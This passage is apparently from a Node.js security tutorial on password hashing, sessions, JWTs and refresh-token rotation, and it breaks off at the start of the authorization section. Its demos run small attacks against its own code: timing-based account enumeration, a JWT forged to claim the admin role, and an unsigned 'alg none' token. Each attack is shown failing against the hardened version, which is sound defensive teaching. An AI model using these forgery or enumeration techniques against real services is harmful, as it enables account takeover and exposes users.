# Chapter 6 — Authentication and Security

> **Goal:** know who is calling (authentication), decide what they may do (authorization), and defend an API against the
> attacks that actually happen: stolen tokens, password guessing, injection, cross-site requests, script injection and
> leaked secrets. Every defence in this chapter is demonstrated by an attack that fails against it.
>
> **Prerequisites:** [Chapter 5](05-Express-and-API-Development.md) (the Express app structure) and
> [crypto](04-Core-Modules.md#48-crypto) from chapter 4.
>
> **Code:** [examples/06-security/](examples/06-security/): an API with login, rotating refresh tokens, roles and
> ownership checks (30 tests), plus 11 attack demos. Dependencies are pinned; `sh run-all.sh` installs them and runs
> everything. Outputs are from Node 26.14; all tests also pass on Node 24.

---

## Table of contents

- [6.1 Authentication vs authorization](#61-authentication-vs-authorization)
- [6.2 Password hashing with Argon2 and bcrypt](#62-password-hashing-with-argon2-and-bcrypt)
- [6.3 Session-based authentication](#63-session-based-authentication)
- [6.4 JWT authentication](#64-jwt-authentication)
- [6.5 Access tokens and refresh tokens](#65-access-tokens-and-refresh-tokens)
- [6.6 Sessions vs JWT](#66-sessions-vs-jwt)
- [6.7 Authorization: roles and ownership](#67-authorization-roles-and-ownership)
- [6.8 OAuth 2.0 and OpenID Connect fundamentals](#68-oauth-20-and-openid-connect-fundamentals)
- [6.9 CORS](#69-cors)
- [6.10 CSRF](#610-csrf)
- [6.11 XSS](#611-xss)
- [6.12 SQL and NoSQL injection](#612-sql-and-nosql-injection)
- [6.13 Helmet and security headers](#613-helmet-and-security-headers)
- [6.14 Rate limiting and brute-force protection](#614-rate-limiting-and-brute-force-protection)
- [6.15 Secure environment variable management](#615-secure-environment-variable-management)
- [6.16 API security best practices](#616-api-security-best-practices)
- [Best practices](#best-practices)
- [Common mistakes](#common-mistakes)
- [Key takeaways](#key-takeaways)
- [Practical exercises](#practical-exercises)
- [Related files](#related-files)
- [Sources](#sources)

---

## 6.1 Authentication vs authorization

### Introduction

- **Authentication (authn)** answers **"who are you?"**: checking a password, a token, a certificate.
- **Authorization (authz)** answers **"what may you do?"**: may this user refund this order?

They are separate steps, always in this order. Authentication without authorization means any logged-in user can do
anything.

### Why it matters

The most common serious API vulnerability is not broken login but broken authorization: a logged-in user changes an id in
the URL and reads someone else's data. It is first in the OWASP API Security Top 10.

### How it works

```mermaid
flowchart LR
    r["Request"] --> a{"Authentication<br/>valid credentials?"}
    a -->|no| u["401 Unauthorized"]
    a -->|yes| z{"Authorization<br/>allowed for this user<br/>and this resource?"}
    z -->|no| f["403 Forbidden<br/>(or 404 to hide existence)"]
    z -->|yes| h["Handler"]
```

```text
┌────────────┬─────────────────────────┬─────────────────────────────┐
│ Aspect     │ Authentication          │ Authorization               │
╞════════════╪═════════════════════════╪═════════════════════════════╡
│ Question   │ Who are you?            │ What may you do?            │
├────────────┼─────────────────────────┼─────────────────────────────┤
│ Input      │ Credentials: password,  │ Identity + action +         │
│            │ token, cookie           │ resource                    │
├────────────┼─────────────────────────┼─────────────────────────────┤
│ Failure    │ 401 Unauthorized        │ 403 Forbidden (or 404)      │
├────────────┼─────────────────────────┼─────────────────────────────┤
│ Where in   │ authenticate middleware │ Role middleware, and checks │
│ Express    │                         │ in services                 │
├────────────┼─────────────────────────┼─────────────────────────────┤
│ Changes    │ Rarely: login method    │ Often: business rules       │
└────────────┴─────────────────────────┴─────────────────────────────┘
```

The HTTP name 401 "Unauthorized" is historical; it means **unauthenticated**. A 401 response should include a
`WWW-Authenticate` header naming the scheme (here `Bearer`).

---

## 6.2 Password hashing with Argon2 and bcrypt

### Introduction

Passwords are stored as **slow, salted hashes**. [Section 4.8](04-Core-Modules.md#48-crypto) explains why (fast hashes are
cracked quickly; salts defeat precomputed tables). This section compares the algorithms, and builds what a real login needs.

### Comparison

```text
┌───────────┬──────────────────────┬─────────────────────────────────┐
│ Algorithm │ Status               │ Notes                           │
╞═══════════╪══════════════════════╪═════════════════════════════════╡
│ Argon2id  │ First choice (OWASP) │ Memory-hard; built into Node    │
│           │                      │ since 24.7                      │
├───────────┼──────────────────────┼─────────────────────────────────┤
│ scrypt    │ Good                 │ Built into Node; memory-hard    │
├───────────┼──────────────────────┼─────────────────────────────────┤
│ bcrypt    │ Acceptable for       │ Only first 72 bytes count; not  │
│           │ existing systems     │ memory-hard                     │
├───────────┼──────────────────────┼─────────────────────────────────┤
│ PBKDF2    │ Only when required   │ Needs very many iterations      │
│           │ (FIPS)               │                                 │
├───────────┼──────────────────────┼─────────────────────────────────┤
│ SHA-256,  │ Never for passwords  │ Billions of guesses per second  │
│ MD5       │                      │                                 │
└───────────┴──────────────────────┴─────────────────────────────────┘
```

### bcrypt's 72-byte limit

```js
// file: demos/bcrypt-72.mjs
import bcrypt from 'bcryptjs';
import { hashPassword, verifyPassword } from '../src/lib/passwords.js';

const prefix = 'a'.repeat(72);
const stored = await bcrypt.hash(prefix + 'the real ending', 10);
console.log('bcrypt accepts a different ending:', await bcrypt.compare(prefix + 'ANYTHING', stored));

const argon = await hashPassword(prefix + 'the real ending');
console.log('argon2id accepts a different ending:', await verifyPassword(prefix + 'ANYTHING', argon));

let t = performance.now(); await bcrypt.hash('password', 10);
console.log('bcryptjs cost 10:', Math.round(performance.now() - t), 'ms (pure JavaScript: on the main thread)');
t = performance.now(); await hashPassword('password');
console.log('argon2id 19 MiB :', Math.round(performance.now() - t), 'ms (on the thread pool)');
```

```text
$ node demos/bcrypt-72.mjs
bcrypt accepts a different ending: true
argon2id accepts a different ending: false
bcryptjs cost 10: 113 ms (pure JavaScript: on the main thread)
argon2id 19 MiB : 84 ms (on the thread pool)
```

bcrypt ignores everything after 72 bytes. Long passphrases, or a scheme that hashes "pepper + password", can lose most of
their strength. `bcryptjs` is pure JavaScript and runs on the main thread (in small slices, but it is still your thread's CPU);
the native `bcrypt` package needs install scripts, which npm 12 blocks by default
([section 1.9](01-NodeJS-Fundamentals.md#19-npm-npx-and-packagejson)).

### Code example: Argon2id with Node's built-in crypto

```js
// file: src/lib/passwords.js
import { argon2, randomBytes, timingSafeEqual } from 'node:crypto';
import { promisify } from 'node:util';

const argon2Async = promisify(argon2);

// OWASP minimum for argon2id: 19 MiB of memory, 2 passes, 1 lane.
export const DEFAULT_PARAMS = Object.freeze({ memory: 19456, passes: 2, parallelism: 1 });
const TAG_LENGTH = 32;

// Stored in the standard PHC string format, which records the parameters:
// $argon2id$v=19$m=19456,t=2,p=1$<salt>$<hash>
export async function hashPassword(password, params = DEFAULT_PARAMS) {
  const salt = randomBytes(16);
  const hash = await derive(password, salt, params, TAG_LENGTH);
  const b64 = (b) => b.toString('base64').replace(/=+$/, '');
  return `$argon2id$v=19$m=${params.memory},t=${params.passes},p=${params.parallelism}$${b64(salt)}$${b64(hash)}`;
}

export async function verifyPassword(password, stored) {
  const parsed = parse(stored);
  if (!parsed) return false;
  const actual = await derive(password, parsed.salt, parsed.params, parsed.hash.length);
  return timingSafeEqual(actual, parsed.hash);
}

// True when a stored hash used weaker parameters than today's: rehash after a successful login.
export function needsRehash(stored, params = DEFAULT_PARAMS) {
  const parsed = parse(stored);
  return !parsed || parsed.params.memory < params.memory || parsed.params.passes < params.passes;
}

function derive(password, salt, { memory, passes, parallelism }, tagLength) {
  return argon2Async('argon2id', {
    message: Buffer.from(password.normalize('NFC')), nonce: salt, memory, passes, parallelism, tagLength,
  });
}

function parse(stored) {
  const m = /^\$argon2id\$v=19\$m=(\d+),t=(\d+),p=(\d+)\$([A-Za-z0-9+/]+)\$([A-Za-z0-9+/]+)$/.exec(String(stored));
  if (!m) return null;
  return {
    params: { memory: +m[1], passes: +m[2], parallelism: +m[3] },
    salt: Buffer.from(m[4], 'base64'),
    hash: Buffer.from(m[5], 'base64'),
  };
}
```

Line by line:

- The **PHC string** (`$argon2id$v=19$m=19456,t=2,p=1$salt$hash`) is the standard format used by most libraries, so hashes can
  be moved between languages.
- Storing the **parameters** with each hash allows raising them later. `needsRehash` detects old hashes; the login rehashes
  them while the plain password is available, and a test checks that a weak hash is upgraded.
- `timingSafeEqual` compares in constant time.
- `normalize('NFC')` treats the two ways of writing "é" as the same password.

The route also limits the password to 256 characters: hashing cost grows with input, and an unlimited field lets one request
send megabytes to hash.

### Login without leaking which accounts exist

A login that returns "no such user" faster than "wrong password" reveals registered emails. That list is then used for
targeted attacks.

```js
// file: demos/timing.mjs
// Can an attacker tell which emails have accounts from the response time?
import { hashPassword, verifyPassword } from '../src/lib/passwords.js';

const users = new Map([['asha@example.com', await hashPassword('correct horse battery')]]);
const dummy = await hashPassword('dummy password for unknown users');

async function naiveLogin(email, password) {
  const hash = users.get(email);
  if (!hash) return false;                         // returns immediately: fast
  return verifyPassword(password, hash);          // slow
}
async function safeLogin(email, password) {
  const ok = await verifyPassword(password, users.get(email) ?? dummy);   // always one hash
  return users.has(email) && ok;
}
async function median(fn, email) {
  const times = [];
  for (let i = 0; i < 15; i++) { const t = performance.now(); await fn(email, 'wrong password'); times.push(performance.now() - t); }
  return times.sort((a, b) => a - b)[7];
}
for (const [label, fn] of [['naive', naiveLogin], ['safe ', safeLogin]]) {
  const known = await median(fn, 'asha@example.com');
  const unknown = await median(fn, 'nobody@example.com');
  console.log(`${label}: existing user ${known.toFixed(1)} ms, unknown user ${unknown.toFixed(1)} ms`);
}
```

```text
$ node demos/timing.mjs
naive: existing user 58.6 ms, unknown user 0.0 ms
safe : existing user 45.4 ms, unknown user 45.5 ms
```

The fix in [auth.service.js](examples/06-security/src/modules/auth/auth.service.js): when the email is unknown, verify
against a **dummy hash** anyway, and return **the same message** in both cases:

```js
const ok = await verifyPassword(password, user?.passwordHash ?? (await dummyHash));
if (!user || !ok) throw unauthenticated('Invalid email or password');
```

The same applies to "forgot password" (always answer "if this email exists, we sent a link") and, ideally, to registration
(answer the same and send an email). The example's registration still returns 409 for a taken email, to keep it short; that is a
deliberate, documented trade-off many products accept for better usability.

---

## 6.3 Session-based authentication

### Introduction

With **sessions**, the server stores the login state (who the user is) and gives the browser a **session id** in a cookie.
Each request sends the cookie; the server looks the id up.

### How it works

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Server
    participant St as Session store (Redis)
    B->>S: POST /login (email, password)
    S->>S: verify password
    S->>St: save { userId: 7 } under a new random id
    S-->>B: Set-Cookie: sid=<id>, HttpOnly, Secure, SameSite=Lax
    B->>S: GET /me (Cookie: sid=<id>)
    S->>St: load session <id>
    St-->>S: { userId: 7 }
    S-->>B: 200 { userId: 7 }
    B->>S: POST /logout
    S->>St: delete <id>
```

```js
// file: demos/sessions.mjs
// Session-based authentication with express-session. The server keeps the state; the cookie holds only an id.
import express from 'express';
import session from 'express-session';

const app = express();
app.use(express.json());
app.use(session({
  name: 'sid',                              // not the default "connect.sid", which names the library
  secret: 'replace-with-32-random-bytes-from-a-secret-store',
  resave: false,
  saveUninitialized: false,                 // no session (and no cookie) until something is stored
  cookie: { httpOnly: true, sameSite: 'lax', secure: false, maxAge: 30 * 60_000 },   // secure: true in production
  // store: new RedisStore(...)  -- the default MemoryStore leaks and is per process
}));

app.post('/login', (req, res, next) => {
  if (req.body.password !== 'right password') return res.status(401).end();
  // New session id at login: an id planted before login (session fixation) becomes useless.
  req.session.regenerate((err) => {
    if (err) return next(err);
    req.session.userId = 7;
    res.json({ ok: true });
  });
});
app.get('/me', (req, res) => (req.session.userId ? res.json({ userId: req.session.userId }) : res.status(401).end()));
app.post('/logout', (req, res, next) => req.session.destroy((err) => (err ? next(err) : res.clearCookie('sid').status(204).end())));

const server = app.listen(0, async () => {
  const base = `http://localhost:${server.address().port}`;
  const sid = (res) => res.headers.getSetCookie().find((c) => c.startsWith('sid='))?.split(';')[0];

  console.log('anonymous GET sets a cookie?', sid(await fetch(`${base}/me`)) !== undefined);
  const before = await fetch(`${base}/me`);                        // pretend an attacker planted a session id
  const login = await fetch(`${base}/login`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"password":"right password"}' });
  const cookie = sid(login);
  console.log('Set-Cookie:', login.headers.getSetCookie()[0].replace(/sid=[^;]+/, 'sid=<signed id>'));
  console.log('me with cookie:', await (await fetch(`${base}/me`, { headers: { cookie } })).text());
  await fetch(`${base}/logout`, { method: 'POST', headers: { cookie } });
  console.log('me after logout:', (await fetch(`${base}/me`, { headers: { cookie } })).status);
  console.log('cookie value is signed, not data:', decodeURIComponent(cookie).startsWith('sid=s:'), sid(before) === undefined);
  server.close();
});
```

```text
$ node demos/sessions.mjs
anonymous GET sets a cookie? false
Set-Cookie: sid=<signed id>; Path=/; Expires=Wed, 02 Dec 2026 05:48:45 GMT; HttpOnly; SameSite=Lax
me with cookie: {"userId":7}
me after logout: 401
cookie value is signed, not data: true true
```

Key settings:

- **`regenerate` at login.** If an attacker can plant a known session id in a victim's browser before login (**session
  fixation**), the victim would log in to the attacker's session. A new id at login defeats it.
- **`saveUninitialized: false`**: no session and no cookie for anonymous visitors, which saves storage and is better for
  privacy rules.
- **The cookie holds only a signed id.** Data stays on the server.
- **The default MemoryStore is for development only**: it grows without limit and is per process. Use Redis (`connect-redis`) or a
  database in production (chapter 8).
- **Logout destroys the session on the server.** This is the strength of sessions: revocation is immediate.

### Cookie attributes

```text
┌─────────────────┬─────────────────────────┬────────────────────────┐
│ Attribute       │ Effect                  │ Set it                 │
╞═════════════════╪═════════════════════════╪════════════════════════╡
│ HttpOnly        │ JavaScript cannot read  │ Always, for auth       │
│                 │ the cookie              │ cookies                │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ Secure          │ Sent only over HTTPS    │ Always in production   │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ SameSite=Lax    │ Not sent on cross-site  │ Default choice for     │
│                 │ POST, sent on top-level │ sessions               │
│                 │ links                   │                        │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ SameSite=Strict │ Never sent from other   │ Refresh tokens, admin  │
│                 │ sites                   │ apps                   │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ SameSite=None   │ Always sent (requires   │ Only for intended      │
│                 │ Secure)                 │ cross-site use         │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ Path            │ Sent only under this    │ Narrow it: /auth for   │
│                 │ path                    │ refresh tokens         │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ Max-Age /       │ Lifetime                │ Short for sensitive    │
│ Expires         │                         │ apps                   │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ Domain          │ Shared with subdomains  │ Usually leave unset    │
├─────────────────┼─────────────────────────┼────────────────────────┤
│ __Host- prefix  │ Requires Secure,        │ Strong default for     │
│                 │ Path=/, no Domain       │ session cookies        │
└─────────────────┴─────────────────────────┴────────────────────────┘
```

---

## 6.4 JWT authentication

### Introduction

A **JSON Web Token (JWT)** is a signed JSON object: `header.payload.signature`, each part base64url-encoded. The server signs
it at login; on later requests it **verifies the signature** instead of looking anything up.

### Why it matters

Verification needs only the key, so any instance or service can authenticate a request without a shared session store. The cost
is that a JWT **cannot be revoked** before it expires, which shapes the whole design of [section 6.5](#65-access-tokens-and-refresh-tokens).

### How it works

```js
// file: src/lib/tokens.js
import { createHash, randomBytes } from 'node:crypto';
import { SignJWT, jwtVerify, errors } from 'jose';

const ISSUER = 'shop-api';
const AUDIENCE = 'shop-web';
export const ACCESS_TOKEN_TTL_SECONDS = 15 * 60;

export async function signAccessToken(user, key, { now = Date.now() } = {}) {
  return new SignJWT({ role: user.role })
    .setProtectedHeader({ alg: 'HS256', typ: 'JWT' })
    .setSubject(String(user.id))
    .setIssuer(ISSUER)
    .setAudience(AUDIENCE)
    .setIssuedAt(Math.floor(now / 1000))
    .setExpirationTime(Math.floor(now / 1000) + ACCESS_TOKEN_TTL_SECONDS)
    .sign(key);
}

// Returns the claims, or null for any invalid token: bad signature, expired, wrong issuer or audience.
export async function verifyAccessToken(token, key, { now = Date.now() } = {}) {
  try {
    const { payload } = await jwtVerify(token, key, {
      algorithms: ['HS256'],                     // never accept the algorithm the token asks for
      issuer: ISSUER,
      audience: AUDIENCE,
      currentDate: new Date(now),
      clockTolerance: 5,                         // seconds, for clocks that differ slightly
    });
    return payload;
  } catch (err) {
    if (err instanceof errors.JOSEError) return null;
    throw err;
  }
}

// Refresh tokens are random, not JWTs. The database stores only their hash.
export const newRefreshToken = () => randomBytes(32).toString('base64url');
export const hashToken = (token) => createHash('sha256').update(token).digest('hex');
```

- **Claims**: `sub` (subject: the user id), `iss` (issuer), `aud` (audience: who the token is for), `iat` and `exp` (issued and
  expiry times), plus your own (`role`).
- **`algorithms: ['HS256']`**: the token's header names its algorithm, and an attacker controls the header. Always state the
  allowed algorithms on the verifying side.
- **Issuer and audience** are checked, so that a token issued for one service cannot be used at another that shares a key.
- **15-minute lifetime**: short, because it cannot be revoked.
- `clockTolerance` allows a few seconds of difference between servers' clocks.

### JWT pitfalls, tested

```js
// file: demos/jwt-pitfalls.mjs
import { SignJWT, UnsecuredJWT, decodeJwt, jwtVerify } from 'jose';
import { randomBytes } from 'node:crypto';

const key = randomBytes(32);
const token = await new SignJWT({ role: 'customer', email: 'asha@example.com' })
  .setProtectedHeader({ alg: 'HS256' }).setSubject('7').setIssuer('shop-api').setAudience('shop-web')
  .setExpirationTime('15m').sign(key);

console.log('a JWT is three base64url parts:', token.split('.').length);
console.log('anyone can read the payload:', decodeJwt(token));

const check = async (label, t, options = {}) => {
  try {
    await jwtVerify(t, key, { algorithms: ['HS256'], issuer: 'shop-api', audience: 'shop-web', ...options });
    console.log(label.padEnd(26), 'accepted');
  } catch (e) { console.log(label.padEnd(26), 'rejected:', e.code); }
};
await check('valid', token);
const [h, , s] = token.split('.');
const forged = Buffer.from(JSON.stringify({ ...decodeJwt(token), role: 'admin' })).toString('base64url');
await check('payload changed to admin', `${h}.${forged}.${s}`);
await check('alg "none"', new UnsecuredJWT({ sub: '7', role: 'admin' }).setIssuer('shop-api').setAudience('shop-web').encode());
await check('token for another service', token, { audience: 'billing' });
await check('expired', token, { currentDate: new Date(Date.now() + 16 * 60_000) });
await check('signed with another key', await new SignJWT({}).setProtectedHeader({ alg: 'HS256' }).sign(randomBytes(32)));
```

```text
$ node demos/jwt-pitfalls.mjs
a JWT is three base64url parts: 3
anyone can read the payload: {
  role: 'customer',
  email: 'asha@example.com',
  sub: '7',
  iss: 'shop-api',
  aud: 'shop-web',
  exp: 1796189629
}
valid                      accepted
payload changed to admin   rejected: ERR_JWS_SIGNATURE_VERIFICATION_FAILED
alg "none"                 rejected: ERR_JOSE_ALG_NOT_ALLOWED
token for another service  rejected: ERR_JWT_CLAIM_VALIDATION_FAILED
expired                    rejected: ERR_JWT_EXPIRED
signed with another key    rejected: ERR_JWS_SIGNATURE_VERIFICATION_FAILED
```

- **The payload is readable by anyone.** A JWT is signed, not encrypted. Never put secrets or personal data you would not show the
  user in it.
- **`alg: none`** (an unsigned token) is a historic attack on libraries that trusted the header. `jose` refuses it.
- The tests also check an HS512 token made with the same secret, a token from another issuer, and a valid token sent with the
  `Basic` scheme: all rejected.

### Choosing the signing algorithm

```text
┌────────────┬──────────────┬────────────────────┬───────────────────┐
│ Algorithm  │ Key          │ Who can verify     │ Use when          │
╞════════════╪══════════════╪════════════════════╪═══════════════════╡
│ HS256      │ One shared   │ Anyone with the    │ One service signs │
│            │ secret (32+  │ secret, who could  │ and verifies      │
│            │ random       │ also create tokens │                   │
│            │ bytes)       │                    │                   │
├────────────┼──────────────┼────────────────────┼───────────────────┤
│ EdDSA      │ Private key  │ Anyone with the    │ Several services, │
│ (Ed25519), │ signs,       │ public key; only   │ or third parties, │
│ ES256      │ public key   │ the issuer can     │ verify            │
│            │ verifies     │ sign               │                   │
├────────────┼──────────────┼────────────────────┼───────────────────┤
│ RS256      │ RSA key pair │ Same as above      │ Compatibility     │
│            │              │                    │ (many identity    │
│            │              │                    │ providers)        │
└────────────┴──────────────┴────────────────────┴───────────────────┘
```

This API uses HS256 because it verifies its own tokens. [Section 6.8](#68-oauth-20-and-openid-connect-fundamentals) shows
verification with a public key fetched from a **JWKS** endpoint, the way services verify tokens from an identity provider.

### The authenticate middleware

```js
// file: src/middleware/authenticate.js
import { unauthenticated } from '#lib/errors';
import { verifyAccessToken } from '#lib/tokens';

// Authentication: who is calling? Sets req.user, or rejects with 401.
export function authenticate(config) {
  return async (req, res, next) => {
    const [scheme, token] = (req.get('authorization') ?? '').split(' ');
    if (scheme !== 'Bearer' || !token) throw unauthenticated();
    const claims = await verifyAccessToken(token, config.accessTokenKey);
    if (!claims) throw unauthenticated('Invalid or expired token');
    req.user = { id: Number(claims.sub), role: claims.role };
    next();
  };
}
```

---

## 6.5 Access tokens and refresh tokens

### Introduction

- An **access token** is short-lived (15 minutes) and sent with every API request.
- A **refresh token** is long-lived (30 days), sent **only** to get a new access token, and stored by the server so it **can be
  revoked**.

### Why it matters

It combines the strengths of both approaches: requests are verified without a database lookup, while logout and theft response
still work, through the refresh token.

### How it works: rotation and reuse detection

```mermaid
sequenceDiagram
    participant B as Browser (SPA)
    participant A as API
    participant DB as Token store
    B->>A: POST /auth/login
    A->>DB: save hash(R1), family F
    A-->>B: access token (body), R1 (HttpOnly cookie)
    Note over B: 15 minutes later, the access token expires
    B->>A: POST /auth/refresh (cookie R1)
    A->>DB: mark R1 used, save hash(R2) in family F
    A-->>B: new access token, R2 (cookie)
    Note over B,A: an attacker who stole R1 tries it
    B->>A: POST /auth/refresh (cookie R1, used already)
    A->>DB: R1 was used: revoke all of family F
    A-->>B: 401 reuse detected
```

```js
// file: src/modules/auth/auth.service.js
import { randomUUID } from 'node:crypto';
import { AppError, unauthenticated } from '#lib/errors';
import { hashPassword, needsRehash, verifyPassword } from '#lib/passwords';
import { hashToken, newRefreshToken, signAccessToken } from '#lib/tokens';

export const REFRESH_TOKEN_TTL_MS = 30 * 24 * 3600 * 1000;

export function createAuthService({ users, refreshTokens, config, now = Date.now }) {
  // Verifying against this when the email is unknown makes both cases take the same time.
  const dummyHash = hashPassword(randomUUID());

  async function issueTokens(user, family = randomUUID()) {
    const refreshToken = newRefreshToken();
    await refreshTokens.save(hashToken(refreshToken), { userId: user.id, family, expiresAt: now() + REFRESH_TOKEN_TTL_MS });
    return { accessToken: await signAccessToken(user, config.accessTokenKey, { now: now() }), refreshToken };
  }

  return {
    async register({ email, password }) {
      if (await users.findByEmail(email)) {
        // Saying "already registered" reveals who has an account. A real app sends an email instead
        // and answers the same way in both cases. Here the conflict is reported to keep the example small.
        throw new AppError(409, 'EMAIL_TAKEN', 'This email is already registered');
      }
      const user = await users.insert({ email, passwordHash: await hashPassword(password) });
      return { id: user.id, email: user.email, role: user.role };
    },

    async login({ email, password }) {
      const user = await users.findByEmail(email);
      const ok = await verifyPassword(password, user?.passwordHash ?? (await dummyHash));
      // One message for both "no such user" and "wrong password".
      if (!user || !ok) throw unauthenticated('Invalid email or password');
      if (needsRehash(user.passwordHash)) await users.updatePasswordHash(user.id, await hashPassword(password));
      return { user, ...(await issueTokens(user)) };
    },

    // Rotation: every refresh token works once. Reusing one means it was stolen, so the whole family is revoked.
    async refresh(refreshToken) {
      const hash = hashToken(refreshToken ?? '');
      const stored = await refreshTokens.find(hash);
      if (!stored || stored.expiresAt <= now()) throw unauthenticated('Invalid refresh token');
      if (!(await refreshTokens.markUsed(hash, now()))) {
        await refreshTokens.revokeFamily(stored.family);
        throw unauthenticated('Refresh token reuse detected; please log in again');
      }
      const user = await users.findById(stored.userId);
      if (!user) throw unauthenticated('Invalid refresh token');
      return issueTokens(user, stored.family);
    },

    async logout(refreshToken) {
      const stored = refreshToken && (await refreshTokens.find(hashToken(refreshToken)));
      if (stored) await refreshTokens.revokeFamily(stored.family);
    },

    async logoutEverywhere(userId) {
      await refreshTokens.revokeUser(userId);
    },
  };
}
```

Line by line:

- **Refresh tokens are random strings, not JWTs.** They are checked against the database anyway, so a signature adds nothing.
- **Only their SHA-256 hash is stored.** A leaked token table cannot be used to log in. (A fast hash is fine here: the token has 256
  random bits, so it cannot be guessed, unlike a password.)
- **Rotation:** each refresh token works **once**. If both the user and a thief hold it, whoever uses it second triggers **reuse
  detection**, and the whole family (that login's chain of tokens) is revoked. The thief's access ends within 15 minutes at most.
- **`markUsed` checks and changes in one step.** The test sends two refreshes with the same token at the same time: one gets 200, the
  other 401. A "find, then update" version would let both succeed ([section 2.7](02-JavaScript-for-NodeJS.md#27-asyncawait),
  trap 4). In a database this is `UPDATE ... SET used_at = now() WHERE hash = $1 AND used_at IS NULL`, checking the row count.
- **Logout** revokes the family; **logout-all** revokes every family of the user, for example after a password change.

Rotation has one known cost: if a legitimate client sends two refreshes in parallel (two browser tabs), the second looks like reuse
and logs the user out. SPAs usually make sure only one refresh runs at a time, or servers allow a few seconds of grace.

### Where should the browser keep tokens?

```text
┌────────────────┬─────────────────┬──────────────────────┬──────────┐
│ Storage        │ XSS can steal   │ Sent automatically   │ Survives │
│                │ it?             │ (CSRF risk)?         │ reload?  │
╞════════════════╪═════════════════╪══════════════════════╪══════════╡
│ localStorage   │ Yes             │ No                   │ Yes      │
├────────────────┼─────────────────┼──────────────────────┼──────────┤
│ JavaScript     │ Harder: only    │ No                   │ No       │
│ memory         │ while the page  │                      │          │
│                │ runs            │                      │          │
├────────────────┼─────────────────┼──────────────────────┼──────────┤
│ HttpOnly       │ No              │ Yes: needs SameSite  │ Yes      │
│ cookie         │                 │ and Origin checks    │          │
└────────────────┴─────────────────┴──────────────────────┴──────────┘
```

The design here, common for SPAs: the **access token in memory** (lost on reload, which is fine), the **refresh token in an
HttpOnly, Secure, SameSite=Strict cookie limited to `Path=/auth`**. After a reload, the SPA calls `/auth/refresh` to get a new access
token. XSS cannot read the refresh token, and the cookie is never sent to the rest of the API. The routes using the cookie are
protected against CSRF ([section 6.10](#610-csrf)).

```js
// file: src/modules/auth/auth.routes.js
import { Router } from 'express';
import { z } from 'zod';
import { validationError } from '#lib/errors';
import { REFRESH_TOKEN_TTL_MS } from './auth.service.js';

const credentials = z.strictObject({
  email: z.email().max(254).transform((e) => e.toLowerCase()),
  password: z.string().min(12, 'Use at least 12 characters').max(256),   // a maximum keeps hashing cost bounded
});

const parse = (schema, data) => {
  const r = schema.safeParse(data ?? {});
  if (!r.success) throw validationError(r.error.issues.map((i) => ({ path: i.path.join('.'), message: i.message })));
  return r.data;
};

export function createAuthRouter({ auth, throttle, config, authenticate, requireTrustedOrigin }) {
  const router = Router();
  const cookie = {
    httpOnly: true,                        // JavaScript cannot read it, so XSS cannot steal it
    secure: config.secureCookies,          // HTTPS only (off in local development over http)
    sameSite: 'strict',                    // not sent with requests started by other sites
    path: '/auth',                         // sent only to the auth routes, not the whole API
    maxAge: REFRESH_TOKEN_TTL_MS,
  };

  router.post('/register', async (req, res) => {
    res.status(201).json({ data: await auth.register(parse(credentials, req.body)) });
  });

  router.post('/login', async (req, res) => {
    // Validate only the shape here: a weak password at login is just a wrong password.
    const { email, password } = parse(credentials.extend({ password: z.string().min(1).max(256) }), req.body);
    throttle.check(email);
    let result;
    try {
      result = await auth.login({ email, password });
    } catch (err) {
      if (err.status === 401) throttle.fail(email);
      throw err;
    }
    throttle.succeed(email);
    res.cookie('refresh_token', result.refreshToken, cookie);
    res.json({ data: { accessToken: result.accessToken, tokenType: 'Bearer', user: { id: result.user.id, role: result.user.role } } });
  });

  // Cookie-authenticated routes need CSRF protection.
  router.post('/refresh', requireTrustedOrigin, async (req, res) => {
    const tokens = await auth.refresh(req.cookies.refresh_token);
    res.cookie('refresh_token', tokens.refreshToken, cookie);
    res.json({ data: { accessToken: tokens.accessToken, tokenType: 'Bearer' } });
  });

  router.post('/logout', requireTrustedOrigin, async (req, res) => {
    await auth.logout(req.cookies.refresh_token);
    res.clearCookie('refresh_token', { ...cookie, maxAge: undefined });
    res.status(204).end();
  });

  router.post('/logout-all', authenticate, async (req, res) => {
    await auth.logoutEverywhere(req.user.id);
    res.status(204).end();
  });

  router.get('/me', authenticate, (req, res) => res.json({ data: req.user }));
  return router;
}
```

---

## 6.6 Sessions vs JWT

```text
┌───────────────┬─────────────────┬──────────────────────────────────┐
│ Aspect        │ Server sessions │ JWT access + refresh tokens      │
╞═══════════════╪═════════════════╪══════════════════════════════════╡
│ State         │ On the server   │ In the token; refresh tokens on  │
│               │ (Redis)         │ the server                       │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Lookup per    │ Yes: one fast   │ No: verify the signature         │
│ request       │ read            │                                  │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Logout and    │ Immediate       │ Access token stays valid until   │
│ revocation    │                 │ it expires                       │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Size per      │ A small id      │ Larger: the payload and          │
│ request       │                 │ signature                        │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Changes to    │ Immediate       │ After the access token expires   │
│ roles         │                 │                                  │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Several       │ Need the shared │ Verify with a public key         │
│ services      │ store           │                                  │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Mobile and    │ Possible,       │ Natural (Authorization header)   │
│ server        │ cookies are     │                                  │
│ clients       │ awkward         │                                  │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ CSRF          │ Needs SameSite  │ Not for header tokens; yes for   │
│               │ and checks      │ the refresh cookie               │
├───────────────┼─────────────────┼──────────────────────────────────┤
│ Complexity    │ Low             │ Higher: rotation, reuse          │
│               │                 │ detection                        │
└───────────────┴─────────────────┴──────────────────────────────────┘
```

**Recommendation.** For a web app with its own backend on the same site, server-side **sessions** are simpler and easier to get
right. Use **JWTs** when other services must verify identity without calling you, for mobile and third-party clients, or when an
identity provider issues them. Either way, the hard parts (hashing, rate limits, authorization) are the same.

---

## 6.7 Authorization: roles and ownership

### Introduction

Two kinds of rules decide most authorization:

- **Role-based (RBAC):** what may an **admin**, a **support** agent, a **customer** do?
